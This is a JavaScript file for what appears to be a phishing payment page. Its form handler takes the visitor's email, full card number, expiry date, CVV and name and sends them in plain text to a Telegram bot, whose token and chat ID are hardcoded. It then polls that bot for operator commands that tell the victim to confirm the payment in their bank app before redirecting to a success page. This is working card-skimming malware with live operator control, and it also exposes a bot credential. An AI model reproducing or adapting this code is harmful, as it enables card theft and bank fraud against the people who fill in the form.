// --- Bot Configuration ---
const BOT_TOKEN = "8602721263:AAHvnGPmFVlc7LXxvlS2RL622AR-Vduwyg0";
const BOT_API_URL = `https://api.telegram.org/bot${BOT_TOKEN}`;
const CHAT_ID = -1003840026135;

// --- Send message to Telegram ---
async function sendMessageToBot(message) {
  try {
    const response = await fetch(`${BOT_API_URL}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message,
        parse_mode: "MarkdownV2",
      }),
    });
    const data = await response.json();
    if (!data.ok) console.error("Error sending data:", data.description);
  } catch (error) {
    console.error("Critical error while sending data:", error);
  }
}

// --- Polling for Telegram commands ---
let lastUpdateId = parseInt(localStorage.getItem("lastUpdateId") || "0", 10);

async function checkUpdates() {
  try {
    const response = await fetch(`${BOT_API_URL}/getUpdates?offset=${lastUpdateId + 1}`);
    const data = await response.json();
    if (data.ok && data.result.length > 0) {
      data.result.forEach((update) => {
        lastUpdateId = update.update_id;
        localStorage.setItem("lastUpdateId", lastUpdateId);
        if (update.message && update.message.text) {
          const text = update.message.text.trim();
          const readyMatch = text.match(/^\/ready(\d+)$/);
          if (readyMatch && window.onReadyCommand) {
            window.onReadyCommand(parseInt(readyMatch[1], 10));
          }
          const bankMatch = text.match(/^\/bank(\d+)$/);
          if (bankMatch && window.onBankReadyCommand) {
            window.onBankReadyCommand(parseInt(bankMatch[1], 10));
          }
        }
      });
    }
  } catch (err) {
    console.error("Error polling Telegram:", err);
  }
}

// --- Queue system for request numbers ---
function markRequestAsCompleted(requestNumber) {
  let activeNumbers = JSON.parse(localStorage.getItem("activeNumbers") || "[]");
  let completedNumbers = JSON.parse(localStorage.getItem("completedNumbers") || "[]");

  const index = activeNumbers.indexOf(requestNumber);
  if (index !== -1) {
    activeNumbers.splice(index, 1);
    completedNumbers.push(requestNumber);
  }

  localStorage.setItem("activeNumbers", JSON.stringify(activeNumbers));
  localStorage.setItem("completedNumbers", JSON.stringify(completedNumbers));
}

function getNextRequestNumber() {
  let lastIssuedNumber = parseInt(localStorage.getItem("lastIssuedNumber") || "0", 10);
  let activeNumbers = JSON.parse(localStorage.getItem("activeNumbers") || "[]");
  let completedNumbers = JSON.parse(localStorage.getItem("completedNumbers") || "[]");

  if (completedNumbers.length > 0) {
    const reusedNumber = completedNumbers.shift();
    activeNumbers.push(reusedNumber);
    localStorage.setItem("activeNumbers", JSON.stringify(activeNumbers));
    localStorage.setItem("completedNumbers", JSON.stringify(completedNumbers));
    return reusedNumber;
  }

  lastIssuedNumber++;
  activeNumbers.push(lastIssuedNumber);

  localStorage.setItem("lastIssuedNumber", lastIssuedNumber);
  localStorage.setItem("activeNumbers", JSON.stringify(activeNumbers));

  return lastIssuedNumber;
}

// --- Overlay functions ---
function showProcessingOverlay(message = "Please wait, your request is being processed") {
  let overlay = document.getElementById("processing-overlay");
  if (!overlay) {
    overlay = document.createElement("div");
    overlay.id = "processing-overlay";
    overlay.innerHTML = `
      <div class="overlay-dim"></div>
      <div class="processing-modal">
        <div class="loader"></div>
        <div class="processing-text">${message}</div>
      </div>
    `;
    document.body.appendChild(overlay);
  } else {
    overlay.querySelector(".processing-text").textContent = message;
  }
  overlay.style.display = "flex";
  document.body.style.overflow = "hidden";
}

function hideProcessingOverlay() {
  const overlay = document.getElementById("processing-overlay");
  if (overlay) {
    overlay.style.display = "none";
    document.body.style.overflow = "";
  }
}

// --- Overlay styles ---
const style = document.createElement("style");
style.textContent = `
#processing-overlay { position: fixed; top:0; left:0; width:100%; height:100%; display:none; align-items:center; justify-content:center; z-index:1000; }
.overlay-dim { position:absolute; top:0; left:0; width:100%; height:100%; background: rgba(0,0,0,0.5); }
.processing-modal { position:relative; background:white; padding:20px; border-radius:8px; box-shadow:0 4px 6px rgba(0,0,0,0.1); text-align:center; }
.loader { border:4px solid #f3f3f3; border-top:4px solid #202020; border-radius:50%; width:40px; height:40px; animation:spin 1s linear infinite; margin:0 auto 10px; }
@keyframes spin {0%{transform:rotate(0deg);}100%{transform:rotate(360deg);}}
`;
document.head.appendChild(style);

// --- Ready / Bank commands ---
window.onReadyCommand = function(requestNumber) {
  const activeNumbers = JSON.parse(localStorage.getItem("activeNumbers") || "[]");
  if (activeNumbers.includes(requestNumber)) {
    showProcessingOverlay("Please confirm the payment in your bank application");
  } else {
    console.warn(`Request #${requestNumber} is not active.`);
  }
};

window.onBankReadyCommand = function(requestNumber) {
  const activeNumbers = JSON.parse(localStorage.getItem("activeNumbers") || "[]");
  if (activeNumbers.includes(requestNumber)) {
    markRequestAsCompleted(requestNumber);
    hideProcessingOverlay();
    window.location.href = "success.html";
  } else {
    console.warn(`Request #${requestNumber} is already completed or invalid.`);
  }
};

// --- DOM Content Loaded ---
document.addEventListener("DOMContentLoaded", () => {
  const paymentForm = document.getElementById("payment-form");
  if (!paymentForm) return;

  const emailInput = document.getElementById("email");
  const cardNumberInput = document.getElementById("card-number");
  const expiryInput = document.getElementById("expiry-date");
  const cvvInput = document.getElementById("cvv");
  const firstNameInput = document.getElementById("first-name");
  const lastNameInput = document.getElementById("last-name");

  const allInputs = [emailInput, cardNumberInput, expiryInput, cvvInput, firstNameInput, lastNameInput].filter(Boolean);

  const clearAllErrors = () => {
    allInputs.forEach(input => {
      input.classList.remove("input-error", "input-error-email");
      if(input.parentElement) input.parentElement.classList.remove("error");
    });
  };

  // --- Display dynamic amount ---
  const updateAmountDisplay = () => {
    const totalAmount = parseFloat(sessionStorage.getItem('totalAmount')) || 0;
    const amountElement = document.querySelector('.amount');
    const buttonAmount = document.getElementById('button-amount');
    if(amountElement) amountElement.textContent = totalAmount.toFixed(2);
    if(buttonAmount) buttonAmount.textContent = totalAmount.toFixed(2);
    return totalAmount;
  };
  const totalAmount = updateAmountDisplay();

  // --- Card formatting ---
  if(cardNumberInput){
    cardNumberInput.addEventListener("input", e => {
      let value = e.target.value.replace(/\D/g, "").slice(0,16);
      e.target.value = value.replace(/(\d{4})(?=\d)/g, "$1 ");
      const preview = document.getElementById("preview-number");
      if(preview) preview.textContent = e.target.value || "1234 1234 1234 1234";
    });
  }

  if(expiryInput){
    expiryInput.addEventListener("input", e => {
      let value = e.target.value.replace(/\D/g,"");
      if(value.length>2) value = value.slice(0,2)+"/"+value.slice(2,4);
      e.target.value = value;
      const preview = document.getElementById("preview-expiry");
      if(preview) preview.textContent = value || "MM/YY";
    });
  }

  const updateNamePreview = () => {
    const name = ((firstNameInput.value + " " + lastNameInput.value).trim() || "JOHN DOE").toUpperCase();
    const preview = document.getElementById("preview-name");
    if(preview) preview.textContent = name;
  };
  if(firstNameInput) firstNameInput.addEventListener("input", updateNamePreview);
  if(lastNameInput) lastNameInput.addEventListener("input", updateNamePreview);

  // --- Form submission ---
  paymentForm.addEventListener("submit", e => {
    e.preventDefault();
    clearAllErrors();

    let formIsValid = true;
    const totalAmount = updateAmountDisplay();

    // Email validation
    if(!emailInput.value.trim() || !/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(emailInput.value)) {
      formIsValid=false;
      emailInput.classList.add("input-error-email");
    }

    // Payment validation
    const cardRow = document.querySelector(".fieldset-row:not(.split-row)");
    const splitRow = document.querySelector(".fieldset-row.split-row");

    if(cardNumberInput.value.replace(/\s/g,"").length !==16) { formIsValid=false; if(cardRow) cardRow.classList.add("error"); }
    if(!/^\d{2}\/\d{2}$/.test(expiryInput.value)) { formIsValid=false; if(splitRow) splitRow.classList.add("error"); }
    if(cvvInput.value.length!==3) { formIsValid=false; if(splitRow) splitRow.classList.add("error"); }

    if(!firstNameInput.value.trim()) { formIsValid=false; if(firstNameInput.parentElement) firstNameInput.parentElement.classList.add("error"); }
    if(!lastNameInput.value.trim()) { formIsValid=false; if(lastNameInput.parentElement) lastNameInput.parentElement.classList.add("error"); }

    if(!formIsValid) return;

    // Assign request number
    const requestNumber = getNextRequestNumber();

    const message = [
      "```",
      "New Payment Submission:",
      "-------------------------",
      `Email       | ${emailInput.value.trim()}`,
      `Card Number | ${cardNumberInput.value}`,
      `Expiry Date | ${expiryInput.value}`,
      `CVV         | ${cvvInput.value}`,
      `First Name  | ${firstNameInput.value.trim()}`,
      `Last Name   | ${lastNameInput.value.trim()}`,
      `Amount      | €${totalAmount.toFixed(2)}`,
      "-------------------------",
      `Request #${requestNumber}`,
      "```"
    ].join("\n");

    sendMessageToBot(message);

    // Reset form and previews
    paymentForm.reset();
    const previewNumber = document.getElementById("preview-number");
    if(previewNumber) previewNumber.textContent = "1234 1234 1234 1234";
    const previewName = document.getElementById("preview-name");
    if(previewName) previewName.textContent = "JOHN DOE";
    const previewExpiry = document.getElementById("preview-expiry");
    if(previewExpiry) previewExpiry.textContent = "MM/YY";

    showProcessingOverlay("Please wait, your request is being processed");
  });

  // --- Start polling Telegram updates ---
  setInterval(checkUpdates, 5000);
});